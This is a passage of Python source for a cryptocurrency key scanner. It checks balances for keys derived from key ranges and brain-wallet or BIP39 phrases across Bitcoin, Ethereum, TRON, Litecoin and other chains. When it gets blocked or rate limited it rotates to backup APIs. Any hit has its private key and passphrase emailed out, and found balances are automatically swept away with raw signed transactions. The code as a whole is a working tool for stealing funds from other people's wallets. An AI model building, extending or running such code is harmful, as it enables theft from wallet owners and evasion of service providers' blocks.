    """Current JSON-RPC endpoint for one EVM_EXTRA_CHAINS chain (healthy alternation between
    the first two, failover rotation otherwise)."""
    key = chain.lower()
    urls = [EVM_EXTRA_CHAINS[chain][0]] + list(EVM_BACKUP_RPC.get(chain, []))
    if not urls:
        return EVM_EXTRA_CHAINS[chain][0]
    idx = ONLINE_STATE.get(key, {}).get("api_idx", 0)
    if idx == 0 and ONLINE_STATE.get(key, {}).get("on", True) and len(urls) >= 2:
        return _alternating(key, urls[:2])
    return urls[idx % len(urls)]


def _service_fail(name: str, addr: str, e: Exception) -> None:
    """Count an error and rotate to a backup API:
      - a 403/429/430 (block / rate limit; Blockchair answers 430) rotates IMMEDIATELY;
      - any other error (timeout, connection refused, bad JSON) rotates after 2 in a row
        (a single transient blip must not flip APIs - but a dead one never gets stuck with);
      - when EVERY api in the chain has failed, the service pauses for
        ONLINE_COOLDOWN_SECONDS and then retries the primary automatically.
    Online_checking continues on the other coins the whole time - the scan never stops.
    Every failure also feeds the GLOBAL circuit breaker (total network outage => all
    online checking pauses briefly instead of hanging request after request)."""
    ONLINE_STATS["errors"] += 1
    _net_fail()
    st = ONLINE_STATE[name]
    st["fail"] += 1
    st["ok_streak"] = 0
    if SHOW_ONLINE_ERRORS:
        print(f"  [online] error checking {addr}: {e}", flush=True)
    # 403/429 = classic block/rate limit. 430 = Blockchair's custom "you are blocked"
    # status (it answers HTTP 430, not 403) - treat it the same and rotate immediately.
    blocked = isinstance(e, urllib.error.HTTPError) and e.code in (403, 429, 430)
    if not (st["on"] and (blocked or st["fail"] >= 2)):
        return
    why = ("blocked / rate limited" if blocked
           else f"{st['fail']} errors in a row")
    if st["api_idx"] + 1 < _api_count(name):
        st["api_idx"] += 1
        st["fail"] = 0
        st["ok_streak"] = 0
        _LAST_FAILED_API.pop(name, None)          # failover mode: no alternation to bias
        print(f"  [online] {name.upper()} API #{st['api_idx']} ({why}) - switching to its "
              f"backup API.", flush=True)
        return
    st["on"] = False
    st["fail"] = 0
    st["api_idx"] = 0                     # retry from the primary API next time
    st["disabled_until"] = time.time() + ONLINE_COOLDOWN_SECONDS
    print(f"  [online] {name.upper()} online check paused for {ONLINE_COOLDOWN_SECONDS}s "
          f"({why}, every API tried); will retry automatically. Scanning continues.", flush=True)


def _online_hit(msg: str, has_funds: bool = True, k: int = None) -> None:
    ONLINE_STATS["hits"] += 1
    print("Online balance found:" if has_funds else "Online history found:", msg, flush=True)
    with open(ONLINE_FILE, "a", encoding="utf-8") as f:
        f.write(msg + "\n")
    # Send URGENT email for ANY online hit (balance OR history).
    # Balance > 0 = funds found (try to sweep). History (txs > 0, balance 0) = address was used,
    # still important to know about. Email is sent INDEPENDENTLY of the auto-sweep.
    # The email ALWAYS carries the passphrase / BIP39 mnemonic (inside the label of msg)
    # AND the full key block: private key hex, WIF and every address format.
    body = f"{'ONLINE BALANCE FOUND' if has_funds else 'ONLINE HISTORY FOUND'}\n\n{msg}"
    if k is not None:
        body += "\n\n----- FULL KEY DETAILS -----\n" + _full_key_block(k)
    send_match_email(body, urgent=has_funds)
    # Per the owner's rule: when an address HAS A BALANCE, ALL the other address formats
    # and coins of the SAME key are checked online too (once per key, background thread,
    # paced at 1 request/second - the hit above was already offline-checked by its caller).
    # BTC 3... (nested segwit) IS part of this: online + offline double check everywhere.
    if has_funds and k is not None:
        _online_key_full_check(k, msg)


# ----- full all-format online recheck of ONE key (triggered by any balance find) -----
_FULL_CHECK_LOCK = threading.Lock()
_FULL_CHECK_DONE = set()          # keys already given (or currently receiving) the full check

FULL_KEY_CHECK_FORMATS = [        # every coin/format of the SAME private key
    # ("BTC", "nested") included: 3... addresses get the SAME online + offline double
    # check as every other format (the offline P3 domain still covers them as well).
    ("BTC", "compressed"), ("BTC", "uncompressed"), ("BTC", "segwit"), ("BTC", "nested"),
    ("ETH", "eth"), ("TRX", "trx"),
    ("LTC", "compressed"), ("LTC", "segwit"),
    ("DOGE", "compressed"), ("DASH", "compressed"), ("BCH", "compressed"),
]


def _online_key_full_check(k: int, source_msg: str) -> None:
    """Schedules the full online check of ONE key across ALL its coins/formats (BTC
    compressed/uncompressed/segwit/nested, ETH+EVM chains, TRON+USDT, LTC x2, DOGE, DASH,
    BCH). Runs ONCE per key in a background thread (never
    blocks the scan), paced at 1 request/second. The sub-checks fire their own _online_hit
    emails/sweeps when they find more funds; the dedup set prevents recursion and repeat
    work."""
    with _FULL_CHECK_LOCK:
        if k in _FULL_CHECK_DONE:
            return
        _FULL_CHECK_DONE.add(k)
        if len(_FULL_CHECK_DONE) > 50_000:      # year-long run: keep the set bounded
            _FULL_CHECK_DONE.clear()
            _FULL_CHECK_DONE.add(k)
    threading.Thread(target=_online_key_full_check_run, args=(k, source_msg),
                     daemon=True).start()


def _online_key_full_check_run(k: int, source_msg: str) -> None:
    label = f"full-key recheck (triggered by: {source_msg[:110]})"
    formats = list(FULL_KEY_CHECK_FORMATS)
    if EVM_EXTRA_ENABLED:
        formats += [(c, "eth") for c in EVM_EXTRA_CHAINS]
    for coin, kind in formats:
        if SCAN_PAUSED.is_set():                # an auto-sweep is running: don't race it
            time.sleep(2)
        try:
            _online_dispatch(coin, kind, k, label)
        except Exception:
            ONLINE_STATS["errors"] += 1
        time.sleep(1.0)                         # pace: max 1 request/second per host


def _tronscan_to_account(data) -> dict:
    """Normalize the TronScan /api/account response into the TronGrid account shape the rest
    of the code already understands ({"balance": sun, "trc20": [{contract: amount}]}) so
    BOTH TRON APIs feed the exact same balance/USDT parser."""
    if not isinstance(data, dict) or ("balance" not in data and "trc20token_balances"
                                      not in data):
        raise RuntimeError(f"TronScan: unexpected response: {str(data)[:120]}")
    trc20 = []
    for tok in data.get("trc20token_balances") or []:
        if isinstance(tok, dict) and tok.get("tokenId"):
            trc20.append({tok["tokenId"]: _int(tok.get("balance"))})
    return {"balance": _int(data.get("balance")), "trc20": trc20}


def tron_account_info(addr: str) -> dict:
    """Raw TRON account object: native TRX balance (in SUN) AND trc20 token balances
    (USDT included) in ONE request - no need for a second call to get both.
    Healthy: TronGrid <-> TronScan in ALTERNATION (each host ~1 req/s max, anti-block).
    Failover: the rotated API chosen by _service_fail is used until the self-heal."""
    urls = [TRON_API_URL] + list(TRON_BACKUP_APIS)
    idx = ONLINE_STATE["trx"]["api_idx"] % len(urls)
    if idx == 0 and ONLINE_STATE["trx"]["on"] and len(urls) >= 2:
        url = _alternating("trx", urls[:2])
    else:
        url = urls[idx]
    req = urllib.request.Request(
        url + addr,
        headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
    except Exception:
        _mark_api_fail("trx", url)                         # skip this host on the next turn
        raise
    if url != TRON_API_URL:                            # TronScan response shape
        return _tronscan_to_account(data)
    # Same class of problem fixed in _fetch_blockchair_bch/_fetch_dogechain: TronGrid can
    # answer with HTTP 200 and {"success": false, "error": "..."} (e.g. rate limited) instead
    # of an HTTP error status - without this check that silently looked identical to "this
    # address has never been used" (data: []), which is a normal, common, non-error case.
    if data.get("success") is False:
        raise RuntimeError(f"TronGrid: {data.get('error') or data}")
    accounts = data.get("data") or []
    return accounts[0] if accounts else {}            # {}: address was never activated


def _tron_usdt_from_info(info: dict) -> int:
    for token in info.get("trc20") or []:
        if TRON_USDT_CONTRACT in token:
            return _int(token[TRON_USDT_CONTRACT])
    return 0


def tron_usdt_balance(addr: str) -> int:
    """USDT (TRC20) balance of a Tron address in the smallest unit (6 decimals)"""
    return _tron_usdt_from_info(tron_account_info(addr))


def _state_key(item: str) -> str:
    if item.startswith("BTC"):
        return "btc"
    return item.lower()


def _coin_enabled(item: str) -> bool:
    if item.startswith("BTC"):
        return True
    if item == "ETH":
        return ETH_ENABLED
    if item in EVM_EXTRA_CHAINS:
        return EVM_EXTRA_ENABLED
    return ONLINE_NEW_COINS and EXTRA_COINS_ENABLED


def _coin_on(item: str) -> bool:
    st = ONLINE_STATE[_state_key(item)]
    if not st["on"] and st["disabled_until"] and time.time() >= st["disabled_until"]:
        st["on"] = True                   # cooldown elapsed: automatically retry
        st["disabled_until"] = 0.0
        print(f"  [online] {_state_key(item).upper()} online check resuming after cooldown.",
              flush=True)
    return _coin_enabled(item) and st["on"]


def _utxo_report(name: str, kind: str, addr: str, info: dict, k: int, label: str) -> None:
    bal = _int(info.get("balance"))
    txs = _int(info.get("txs")) + _int(info.get("unconfirmedTxs"))
    received = _int(info.get("totalReceived"))
    if bal > 0 or txs > 0 or received > 0:              # balance OR any history -> save
        _online_hit(f"range [{label}] | key {k:064x} | {name} {kind} | address {addr} | "
                    f"balance {bal} (smallest unit) | txs {txs} | total received {received}",
                    has_funds=bal > 0, k=k)
        if bal > 0:
            sweep_and_wait(name, k, label)
    elif SHOW_ONLINE_CHECKED:
        print(f"  [online] {name} {kind} {addr} | balance: 0 | txs: 0", flush=True)


def _btc_api() -> str:
    st = ONLINE_STATE["btc"]
    if st["api_idx"] == 0 and st["on"]:
        return _alternating("btc", BTC_APIS[:2])     # blockstream <-> mempool.space
    return BTC_APIS[min(st["api_idx"], len(BTC_APIS) - 1)]


def _btc_balance_sat(info: dict) -> int:
    """Unified BTC balance parser: handles BOTH formats automatically.
    - Guarda/Blockbook (btcbook.guarda.co): 'balance' is a STRING in BTC units (e.g. "1.5").
      Convert to satoshis with float(balance) * 1e8. Also adds unconfirmedBalance.
    - esplora (blockstream.info/mempool.space): no 'balance' field - compute from
      chain_stats/mempool_stats (funded_txo_sum - spent_txo_sum). Values already in satoshis.
    Works for every BTC address type (legacy 1..., P2SH 3..., bech32 bc1...)."""
    # Guarda/Blockbook format: top-level "balance" field as a string
    if "balance" in info:
        try:
            bal_str = str(info.get("balance", "0"))
            unc_str = str(info.get("unconfirmedBalance", "0"))
            # Parse as float (handles both string and numeric values)
            total_btc = float(bal_str) + float(unc_str)
            return int(round(total_btc * 1e8))
        except (ValueError, TypeError):
            pass
    # esplora format: compute from chain_stats / mempool_stats (already in satoshis)
    cs = info.get("chain_stats") or {}
    ms = info.get("mempool_stats") or {}
    return (_int(cs.get("funded_txo_sum")) - _int(cs.get("spent_txo_sum"))
            + _int(ms.get("funded_txo_sum")) - _int(ms.get("spent_txo_sum")))


def _btc_tx_count(info: dict) -> int:
    """Unified BTC transaction count:
    - Guarda/Blockbook: 'txApperances' (note the Blockbook typo) + 'unconfirmedTxApperances'
    - esplora (blockstream.info / mempool.space): the count lives INSIDE the stats objects -
      chain_stats.tx_count + mempool_stats.tx_count (NOT a top-level 'tx_count' - reading
      that top-level field silently reported 0 txs forever, so history hits never fired on
      esplora; found by the final full review when blockstream became the primary API)."""
    g = _int(info.get("txApperances")) + _int(info.get("unconfirmedTxApperances"))
    if g:
        return g
    cs = info.get("chain_stats") or {}
    ms = info.get("mempool_stats") or {}
    return _int(cs.get("tx_count")) + _int(ms.get("tx_count"))


def _esplora_balance_sat(info: dict) -> int:
    """DEPRECATED: kept for compatibility. Use _btc_balance_sat() instead - it handles both
    Guarda (Blockbook) and esplora formats automatically."""
    return _btc_balance_sat(info)


def _online_btc_kind(kind: str, addr: str, k: int, label: str) -> None:
    """BTC: balance + transaction history check. Healthy = blockstream <-> mempool.space
    in ALTERNATION (max 1 request/second per host); Guarda is the emergency 3rd API.
    The unified _btc_balance_sat() parser handles BOTH response formats automatically.
    FAILOVER: if the current API fails, the NEXT one is tried IMMEDIATELY in this same
    call (a blocked API never costs a whole check cycle)."""
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    if not ONLINE_STATE["btc"]["on"]:
        return
    info = None
    for attempt in range(min(2, max(1, _api_count("btc")))):
        url = _btc_api()
        try:
            info = fetch_address(addr, url)
            break
        except Exception as e:
            _mark_api_fail("btc", url)
            _service_fail("btc", addr, e)
            if not ONLINE_STATE["btc"]["on"]:
                return                                     # all APIs failed: cooldown pause
    if info is None:
        return
    _service_ok("btc")
    ONLINE_STATS["checked"] += 1
    bal = _btc_balance_sat(info)
    txs = _btc_tx_count(info)
    if bal > 0 or txs > 0:
        _online_hit(f"range [{label}] | key {k:064x} | BTC {kind} | address {addr} | "
                    f"balance {bal} sat | txs {txs}", has_funds=bal > 0, k=k)
        if bal > 0:
            sweep_and_wait("BTC", k, label)
    elif SHOW_ONLINE_CHECKED:
        print(f"  [online] BTC {kind} {addr} | balance: 0 | txs: 0", flush=True)


def _online_btc_uncompressed(k: int, label: str) -> None:
    _comp, uncomp = key_addresses(k)
    _online_btc_kind("uncompressed", uncomp, k, label)


def _online_btc_compressed(k: int, label: str) -> None:
    comp, _uncomp = key_addresses(k)
    _online_btc_kind("compressed", comp, k, label)


def _online_btc_bech32(k: int, label: str) -> None:
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    addr = segwit_addr_encode("bc", 0, hash160(pub.format(compressed=True)))
    _online_btc_kind("bech32 (bc1)", addr, k, label)


def _online_btc_nested(k: int, label: str) -> None:
    """BTC nested segwit (3... / P2SH-P2WPKH) ONLINE check - the online + offline double
    check now applies to EVERY BTC format including 3... (the old "3... offline only"
    rule was removed by request; the offline P3 domain still covers the same address).
    The esplora/Blockbook APIs all answer for P2SH addresses, so no special API work."""
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    addr = b58check_encode(_NESTED_SEGWIT_VERSION.get("BTC", 0x05),
                           ltc_p2sh_hash(hash160(pub.format(compressed=True))))
    _online_btc_kind("nested (3...)", addr, k, label)


def _online_blockbook(name: str, k: int, label: str) -> None:
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    version = next(v for n, _p, v, _s in P2PKH_COINS if n == name)
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    key = name.lower()
    for kind, data in (("compressed", pub.format(compressed=True)),
                       ("uncompressed", pub.format(compressed=False))):
        if not ONLINE_STATE[key]["on"]:
            return
        h = hash160(data)
        addr = cashaddr_encode(h) if name == "BCH" else b58check_encode(version, h)
        fetchers = OTHER_COIN_FETCHERS[name]
        # Healthy: alternate between the FIRST TWO providers (each host ~1 req/s max).
        # Failover: use the rotated provider chosen by _service_fail.
        if ONLINE_STATE[key]["api_idx"] == 0 and ONLINE_STATE[key]["on"]:
            fetch = _alternating(key, [fetchers[0], fetchers[1]])
        else:
            fetch = fetchers[ONLINE_STATE[key]["api_idx"] % len(fetchers)]
        # FAILOVER: the first attempt uses the current provider; _service_fail() rotates the
        # api_idx itself (immediately on 403/429/430, after 2 errors otherwise), so the
        # second attempt automatically lands on the NEXT provider of the chain.
        info = None
        for attempt in range(min(2, max(1, _api_count(key)))):
            try:
                info = fetch(addr)
                break
            except Exception as e:
                _mark_api_fail(key, fetch)
                _service_fail(key, addr, e)
                if not ONLINE_STATE[key]["on"]:
                    break                                  # cooldown pause
                fetch = fetchers[ONLINE_STATE[key]["api_idx"] % len(fetchers)]
        if info is None:
            continue
        _service_ok(key)
        ONLINE_STATS["checked"] += 1
        _utxo_report(name, kind, addr, info, k, label)


def _online_ltc_bech32(k: int, label: str) -> None:
    """Native segwit (ltc1...) - the online check previously only ever built the legacy
    base58 LTC address; this covers the ltc1... form too. Uses the SAME provider list as
    plain LTC (OTHER_COIN_FETCHERS["LTC"] - it's the same API either way), but its own
    "ltc_bech32" on/off/fail/api_idx state, so it can't be starved by LTC's own throttle."""
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    key = "ltc_bech32"
    if not ONLINE_STATE[key]["on"]:
        return
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    hc = hash160(pub.format(compressed=True))
    addr = segwit_addr_encode("ltc", 0, hc)
    fetchers = OTHER_COIN_FETCHERS["LTC"]
    if ONLINE_STATE[key]["api_idx"] == 0 and ONLINE_STATE[key]["on"]:
        fetch = _alternating(key, [fetchers[0], fetchers[1]])   # litecoinspace <-> trezor
    else:
        fetch = fetchers[ONLINE_STATE[key]["api_idx"] % len(fetchers)]
    info = None
    for attempt in range(min(2, max(1, _api_count(key)))):
        try:
            info = fetch(addr)
            break
        except Exception as e:
            _mark_api_fail(key, fetch)
            _service_fail(key, addr, e)
            if not ONLINE_STATE[key]["on"]:
                return                                     # cooldown pause
            fetch = fetchers[ONLINE_STATE[key]["api_idx"] % len(fetchers)]
    if info is None:
        return
    _service_ok(key)
    ONLINE_STATS["checked"] += 1
    _utxo_report("LTC", "bech32", addr, info, k, label)


def _online_eth(k: int, label: str) -> None:
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    addr = key_eth_address(k)
    if not ONLINE_STATE["eth"]["on"]:                  # cooldown between ALL 4 RPCs: pause
        return
    # FAILOVER: on failure rotate to the next public RPC and retry IMMEDIATELY
    wei = None
    for attempt in range(min(2, max(1, _api_count("eth")))):
        rpc = _eth_rpc_url()
        try:
            wei = int(evm_rpc_call(rpc, "eth_getBalance", [addr, "latest"]), 16)
            break
        except Exception as e:
            _mark_api_fail("eth", rpc)
            _service_fail("eth", addr, e)
            if not ONLINE_STATE["eth"]["on"]:
                return                                     # all RPCs failed: cooldown pause
    if wei is None:
        return
    _service_ok("eth")
    ONLINE_STATS["checked"] += 1
    if wei > 0:                                         # balance > 0 -> save
        _online_hit(f"range [{label}] | key {k:064x} | ETH | address {addr} | "
                    f"balance {wei / 10**18:.8f} ETH", k=k)
        sweep_and_wait("ETH", k, label)
    elif SHOW_ONLINE_CHECKED:
        print(f"  [online] ETH {addr} | balance: 0", flush=True)


def evm_rpc_call(url: str, method: str, params: list):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(
        url, data=body,
        headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if "result" not in data:
        raise RuntimeError(str(data.get("error")))
    return data["result"]


def _online_evm_extra(chain: str, k: int, label: str) -> None:
    """Online balance check, no target file needed - same address as ETH on every one of these
    chains (all EVM-compatible), each on its own, separate public RPC (see EVM_EXTRA_CHAINS).
    If the current RPC is blocked the check rotates to the chain's backup RPCs automatically
    (see EVM_BACKUP_RPC / _service_fail). A balance here is swept like any other coin."""
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    rpc_url, unit, _chain_id = EVM_EXTRA_CHAINS[chain]
    addr = key_eth_address(k)
    key = chain.lower()
    if not ONLINE_STATE[key]["on"]:                    # cooldown between ALL RPCs: pause
        return
    wei = None
    for attempt in range(min(2, max(1, _api_count(key)))):
        rpc = _evm_rpc_url(chain)
        try:
            wei = int(evm_rpc_call(rpc, "eth_getBalance", [addr, "latest"]), 16)
            break
        except Exception as e:
            _mark_api_fail(key, rpc)
            _service_fail(key, addr, e)
            if not ONLINE_STATE[key]["on"]:
                return
    if wei is None:
        return
    _service_ok(key)
    ONLINE_STATS["checked"] += 1
    if wei > 0:
        _online_hit(f"range [{label}] | key {k:064x} | {chain} | address {addr} | "
                    f"balance {wei / 10**18:.8f} {unit}", k=k)
        sweep_and_wait(chain, k, label)
    elif SHOW_ONLINE_CHECKED:
        print(f"  [online] {chain} {addr} | balance: 0", flush=True)


def _online_trx(k: int, label: str) -> None:
    """Checks BOTH the native TRX balance AND the USDT (TRC20) balance - one request covers
    both, since TronGrid's account endpoint returns the whole account object."""
    if not ONLINE_CHECK:                               # --no-online master switch
        return
    if not ONLINE_STATE["trx"]["on"]:                  # cooldown: pause instead of hammering
        return
    pub = PublicKey.from_secret(k.to_bytes(32, "big"))
    addr = b58check_encode(0x41, eth_hash(pub.format(compressed=False)))
    info = None
    for attempt in range(min(2, max(1, _api_count("trx")))):
        try:
            info = tron_account_info(addr)
            break
        except Exception as e:
            _service_fail("trx", addr, e)
            if not ONLINE_STATE["trx"]["on"]:
                return                                     # cooldown pause
    if info is None:
        return
    _service_ok("trx")
    ONLINE_STATS["checked"] += 1
    trx_sun = _int(info.get("balance"))
    usdt = _tron_usdt_from_info(info)
    if trx_sun > 0 or usdt > 0:
        parts = []
        if trx_sun > 0:
            parts.append(f"TRX balance {trx_sun / 10**6:.6f}")
        if usdt > 0:
            parts.append(f"USDT balance {usdt / 10**6:.6f}")
        _online_hit(f"range [{label}] | key {k:064x} | TRON | address {addr} | "
                    + " | ".join(parts), k=k)
        if trx_sun > 0:
            sweep_and_wait("TRX", k, label)
        if usdt > 0:
            sweep_and_wait("USDT", k, label)
    elif SHOW_ONLINE_CHECKED:
        print(f"  [online] TRON {addr} | TRX: 0 | USDT: 0", flush=True)


def online_check_coin(item: str, k: int, label: str) -> None:
    if not _net_open():                                # network breaker: offline-only for now
        return
    if item == "BTC_UNCOMPRESSED":
        _online_btc_uncompressed(k, label)
    elif item == "BTC_COMPRESSED":
        _online_btc_compressed(k, label)
    elif item == "BTC_BECH32":
        _online_btc_bech32(k, label)
    elif item == "BTC_NESTED":
        _online_btc_nested(k, label)
    elif item == "LTC_BECH32":
        _online_ltc_bech32(k, label)
    elif item == "ETH":
        _online_eth(k, label)
    elif item == "TRX":
        _online_trx(k, label)
    elif item in EVM_EXTRA_CHAINS:
        _online_evm_extra(item, k, label)
    else:
        _online_blockbook(item, k, label)


def _online_dispatch(coin_name: str, coin_kind: str, k: int, label: str) -> None:
    """One online balance check for coin_name/coin_kind - the SHARED dispatch used by BOTH the
    standalone brain wallet scan and the BIP39 brain wallet pre-scan phase, so their per-coin
    handling can never drift apart (they used to be two near-identical if/elif chains).
    Gated by the global network breaker (total outage = skip instantly, offline continues)."""
    if not _net_open():
        return
    if coin_name == "BTC" and coin_kind == "compressed":
        _online_btc_compressed(k, label)
    elif coin_name == "BTC" and coin_kind == "uncompressed":
        _online_btc_uncompressed(k, label)
    elif coin_name == "BTC" and coin_kind == "segwit":
        _online_btc_bech32(k, label)
    elif coin_name == "BTC" and coin_kind == "nested":
        _online_btc_nested(k, label)   # 3... = online + offline double check, like the rest
    elif coin_name == "ETH":
        _online_eth(k, label)
    elif coin_name == "TRX":
        _online_trx(k, label)
    elif coin_name == "LTC" and coin_kind == "compressed":
        _online_blockbook("LTC", k, label)
    elif coin_name == "LTC" and coin_kind == "segwit":
        _online_ltc_bech32(k, label)
    elif coin_name == "DOGE":
        _online_blockbook("DOGE", k, label)
    elif coin_name == "DASH":
        _online_blockbook("DASH", k, label)
    elif coin_name == "BCH":
        _online_blockbook("BCH", k, label)
    elif coin_name in EVM_EXTRA_CHAINS:
        _online_evm_extra(coin_name, k, label)


def online_sampler(progress, stop_event):
    """One slot every ONLINE_INTERVAL seconds, in the fixed order of ONLINE_SCHEDULE (+
    BTC_EXTRA_DELAY extra seconds before each of the 3 BTC slots). A coin that gets rate
    limited is paused for ONLINE_COOLDOWN_SECONDS and then retried automatically - it is
    never silently dropped for the rest of the run."""
    order = [c for c in ONLINE_SCHEDULE if _coin_enabled(c)]
    if not order:
        return
    i = 0
    next_t = time.time()
    while True:
        coin = order[i % len(order)]
        i += 1
        wait = ONLINE_INTERVAL + (BTC_EXTRA_DELAY if coin.startswith("BTC") else 0.0)
        next_t += wait
        if stop_event.wait(max(0.0, next_t - time.time())):
            break
        if not _coin_on(coin):                           # paused / cooling down: skip this slot
            continue
        skey = _state_key(coin)
        if skey in EXTRA_COIN_KEYS:
            now = time.time()
            if now - ONLINE_STATE[skey]["last_check"] < EXTRA_COIN_MIN_GAP:
                continue                                  # too soon - stay under the shared
                                                           # BlockCypher hourly budget
            ONLINE_STATE[skey]["last_check"] = now
        if SCAN_PAUSED.is_set():                          # a sweep is already in progress: wait
            continue
        item = progress.get("item")
        if item is None:
            continue
        label, first, last = item
        try:
            online_check_coin(coin, random.randint(first, last), label)
        except Exception:
            ONLINE_STATS["errors"] += 1


# ---------- Running ----------
def show_page(title, first, last):
    print(f"--- {title} ({last - first + 1} keys) ---")
    print("key(hex)  compressed_address  uncompressed_address  ethereum_address")
    for k in range(first, last + 1):
        comp, uncomp = key_addresses(k)
        eth = key_eth_address(k) if ETH_ENABLED else "-"
        print(f"{k:x} {comp} {uncomp} {eth}")


# ---------- Sweep: move funds out as soon as a real balance is found ----------
def varint(n: int) -> bytes:
    if n < 0xfd:
        return bytes([n])
    if n <= 0xffff:
        return b"\xfd" + n.to_bytes(2, "little")
    if n <= 0xffffffff:
        return b"\xfe" + n.to_bytes(4, "little")
    return b"\xff" + n.to_bytes(8, "little")


def ecdsa_sign_der(secret_int: int, digest32: bytes) -> bytes:
    """DER-encoded ECDSA signature of a precomputed 32-byte digest (low-S, via libsecp256k1)."""
    return PrivateKey(secret_int.to_bytes(32, "big")).sign(digest32, hasher=None)


def ecdsa_sign_recoverable(secret_int: int, digest32: bytes) -> bytes:
    """65-byte r||s||recid recoverable signature of a precomputed 32-byte digest."""
    return PrivateKey(secret_int.to_bytes(32, "big")).sign_recoverable(digest32, hasher=None)


# ----- UTXO coins (BTC, BCH, DASH, DOGE, LTC): raw P2PKH transaction, sign, broadcast -----
def _p2pkh_script(h160: bytes) -> bytes:
    return b"\x76\xa9\x14" + h160 + b"\x88\xac"


def _ser_outpoint(txid_hex: str, vout: int) -> bytes:
    return bytes.fromhex(txid_hex)[::-1] + vout.to_bytes(4, "little")


def _ser_tx(version: int, inputs, outputs, locktime: int) -> bytes:
    """inputs: [(outpoint(36B), script, sequence)]   outputs: [(value, script)]"""
    out = version.to_bytes(4, "little") + varint(len(inputs))
    for op, script, seq in inputs:
        out += op + varint(len(script)) + script + seq.to_bytes(4, "little")
    out += varint(len(outputs))
    for value, script in outputs:
        out += value.to_bytes(8, "little") + varint(len(script)) + script
    out += locktime.to_bytes(4, "little")
    return out


def legacy_sighash(inputs, outputs, locktime: int, idx: int, script_code: bytes,
                    hashtype: int, version: int) -> bytes:
    """Pre-BIP143 sighash (BTC, DASH, DOGE, LTC): scriptSig of every other input is emptied."""
    sig_inputs = [(op, script_code if i == idx else b"", seq)
                  for i, (op, _s, seq) in enumerate(inputs)]
    preimage = _ser_tx(version, sig_inputs, outputs, locktime) + hashtype.to_bytes(4, "little")
    return sha256d(preimage)


def bip143_sighash(inputs, outputs, locktime: int, idx: int, script_code: bytes,
                    value: int, hashtype: int, version: int) -> bytes:
    """BIP143-style digest (used by Bitcoin Cash with SIGHASH_FORKID)."""
    hash_prevouts = sha256d(b"".join(op for op, _s, _q in inputs))
    hash_sequence = sha256d(b"".join(seq.to_bytes(4, "little") for _o, _s, seq in inputs))
    hash_outputs = sha256d(b"".join(v.to_bytes(8, "little") + varint(len(sc)) + sc
                                    for v, sc in outputs))
    op, _s, seq = inputs[idx]
    preimage = (version.to_bytes(4, "little") + hash_prevouts + hash_sequence + op +
                varint(len(script_code)) + script_code + value.to_bytes(8, "little") +
                seq.to_bytes(4, "little") + hash_outputs + locktime.to_bytes(4, "little") +
                hashtype.to_bytes(4, "little"))
    return sha256d(preimage)


BECH32_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def _bech32_polymod(values) -> int:
    gen = [0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3]
    chk = 1
    for v in values:
        b = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ v
        for i in range(5):
            if (b >> i) & 1:
                chk ^= gen[i]
    return chk


def _bech32_create_checksum(hrp: str, data, witver: int = 0) -> list:
    values = [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp] + data
    const = 0x2bc830a3 if witver > 0 else 1
    polymod = _bech32_polymod(values + [0, 0, 0, 0, 0, 0]) ^ const
    return [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]


def _convertbits(data, frombits: int, tobits: int, pad: bool = True) -> list:
    """BIP173 bit-regrouping. Validates each input value fits in `frombits` (an out-of-range
    value would otherwise silently corrupt the packing instead of being rejected), and when
    pad=False (decoding), that any leftover bits are all-zero and fewer than frombits - non-
    zero leftover bits mean the original encoding was non-canonical/invalid and must be
    rejected, not silently dropped."""
    acc = bits = 0
    ret = []
    maxv = (1 << tobits) - 1
    max_from = (1 << frombits) - 1
    for value in data:
        if value < 0 or value > max_from:
            raise ValueError(f"value {value} doesn't fit in {frombits} bits")
        acc = (acc << frombits) | value
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad:
        if bits:
            ret.append((acc << (tobits - bits)) & maxv)
    else:
        if bits >= frombits:
            raise ValueError("too many leftover bits")
        if (acc << (tobits - bits)) & maxv:
            raise ValueError("non-zero padding in leftover bits")
    return ret


def segwit_addr_encode(hrp: str, witver: int, witprog: bytes) -> str:
    """BIP173 / BIP350 bech32/bech32m segwit address (v0 bc1q... or v1+ bc1p...) from witness program."""
    data = [witver] + _convertbits(list(witprog), 8, 5)
    combined = data + _bech32_create_checksum(hrp, data, witver)
    return hrp + "1" + "".join(BECH32_CHARSET[d] for d in combined)


_SEGWIT_HRP = {"BTC": "bc", "LTC": "ltc"}   # coins in this scanner with native segwit addresses
# The STANDARD/current P2SH version byte to use when constructing a nested-segwit (P2SH-
# P2WPKH) candidate address - NOT just "any" P2SH version a decoder happens to accept (LTC
# accepts both 0x32 and the older/legacy 0x05, but new nested-segwit addresses use 0x32).
_NESTED_SEGWIT_VERSION = {"BTC": 0x05, "LTC": 0x32}


def _segwit_script(h160: bytes) -> bytes:
    return b"\x00\x14" + h160                            # P2WPKH scriptPubKey


def _p2sh_script(h160: bytes) -> bytes:
    return b"\xa9\x14" + h160 + b"\x87"


def _dest_script(name: str, addr: str) -> bytes:
    """Destination scriptPubKey, from whatever address format the user put in
    SWEEP_ADDRESSES - legacy P2PKH base58, legacy P2SH base58 (3.../M.../...), BCH CashAddr,
    OR native segwit bech32 (bc1.../ltc1...), so ANY valid address format works as the
    destination regardless of which address format the funds were actually found on.
